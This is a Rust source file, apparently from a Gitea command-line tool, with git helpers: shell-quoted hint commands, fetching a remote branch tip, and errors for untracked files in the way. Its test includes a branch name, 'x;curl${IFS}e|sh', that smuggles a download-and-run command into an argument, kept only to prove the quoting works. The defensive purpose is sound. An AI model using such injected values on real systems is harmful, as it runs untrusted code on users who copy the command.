//! git refusing to move the work tree over files it would lose: one error for every command
//! that checks out or fast-forwards (`pr checkout`, `pr clean`, `pr backport`, `repo sync`).

use gitea_core::Result;
use gitea_core::context::git::{FetchSpec, GitCtx};

use crate::output::table::defang_line;

/// `git <args>` as a hint prints it: every argument quoted for a POSIX shell where it needs to be
/// ([`gitea_core::dry_run::shell_word`]), since a branch, a remote or a path is anybody's text and
/// the hint is meant to be copied and run. The one way a printed git command is built.
pub fn git_hint(args: &[&str]) -> String {
    let mut out = String::from("git");
    for arg in args {
        out.push(' ');
        out.push_str(&gitea_core::dry_run::shell_word(arg));
    }
    out
}

/// The commit `remote` has for its branch `branch`, as `ls-remote` names it, fetched into this
/// clone so that a fast-forward or reset can move to it by id. Not `<remote>/<branch>`, which a
/// single-branch clone or a narrowed fetch refspec never updates, nor `FETCH_HEAD`, which a dry
/// run's fetch does not write. `None` when the remote has no such branch. Shared by `pr clean`
/// (bringing the base up) and `repo sync`.
pub fn fetch_remote_tip(
    git: &dyn GitCtx,
    remote: &str,
    branch: &str,
    quiet: bool,
) -> Result<Option<String>> {
    let refname = format!("refs/heads/{branch}");
    let Some(tip) = git.ls_remote_ref(remote, &refname)? else { return Ok(None) };
    let spec = FetchSpec::new(remote).with_refspec(refname);
    git.fetch(&if quiet { spec.quiet() } else { spec })?;
    Ok(Some(tip))
}

/// `moved`, with git's refusal to overwrite untracked or ignored files (gea's checkouts and
/// fast-forwards run with `--no-overwrite-ignore`) as a usage error that names them and says
/// what to do. `what` is git's word for the move: `checkout`, `fast-forward`. Any other
/// failure is returned as it was.
pub fn in_the_way<T>(moved: Result<T>, what: &str) -> Result<T> {
    moved.map_err(|err| {
        let Some(paths) = gitea_core::context::git::in_the_way(&err) else { return err };
        const SHOWN: usize = 5;
        let mut list: Vec<String> = paths.iter().take(SHOWN).map(|p| defang_line(p)).collect();
        if paths.len() > SHOWN {
            list.push(format!("and {} more", paths.len() - SHOWN));
        }
        let (s, them) = if paths.len() == 1 { ("", "it") } else { ("s", "them") };
        super::usage(format!(
            "the {what} would overwrite {} untracked or ignored file{s} you have locally: {}; \
             move {them} aside (or delete {them}), then run the command again",
            paths.len(),
            list.join(", ")
        ))
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Bug this prevents: a hint naming a branch, a remote or a path pasted into `git …` as typed,
    /// so a branch called `x;curl${IFS}e|sh` printed a command that runs a download when copied.
    /// Every word is quoted for a POSIX shell where it needs to be; a plain one is left bare.
    #[test]
    fn a_git_hint_quotes_every_name() {
        assert_eq!(git_hint(&["branch", "-D", "topic"]), "git branch -D topic");
        assert_eq!(
            git_hint(&["branch", "-D", "x;curl${IFS}e|sh"]),
            "git branch -D 'x;curl${IFS}e|sh'"
        );
        assert_eq!(git_hint(&["remote", "remove", "it's"]), r"git remote remove 'it'\''s'");
    }
}
